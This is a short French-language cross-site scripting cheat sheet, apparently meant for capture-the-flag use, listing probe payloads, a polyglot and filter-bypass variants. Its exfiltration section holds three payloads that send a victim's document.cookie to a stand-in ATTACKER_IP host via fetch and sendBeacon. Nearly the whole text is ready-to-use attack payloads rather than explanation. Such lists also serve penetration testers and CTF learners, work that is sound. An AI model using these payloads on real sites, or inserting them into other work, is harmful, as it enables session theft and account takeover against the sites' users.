# Cross-Site Scripting (XSS)

> Références complètes : [PayloadsAllTheThings - XSS](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection) · [HackTricks - XSS](https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting)

## 1. Sondes & Polyglottes
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><img src=x onerror=alert(1)>
'><svg/onload=alert(1)>
javascript:alert(1)
```

### Polyglotte classique
```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

## 2. Exfiltration de cookies / DOM (CTF Bot)
```html
<script>fetch('http://ATTACKER_IP:8000/?c='+encodeURIComponent(document.cookie))</script>
<img src=x onerror="fetch('http://ATTACKER_IP:8000/?c='+btoa(document.cookie))">
<svg onload="navigator.sendBeacon('http://ATTACKER_IP:8000/', document.cookie)">
```

## 3. Bypasses rapides (sans espaces, sans parenthèses, sans `<script>`)
```html
<svg/onload=alert`1`>
<details open ontoggle=alert(1)>
<body onpageshow=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">
```
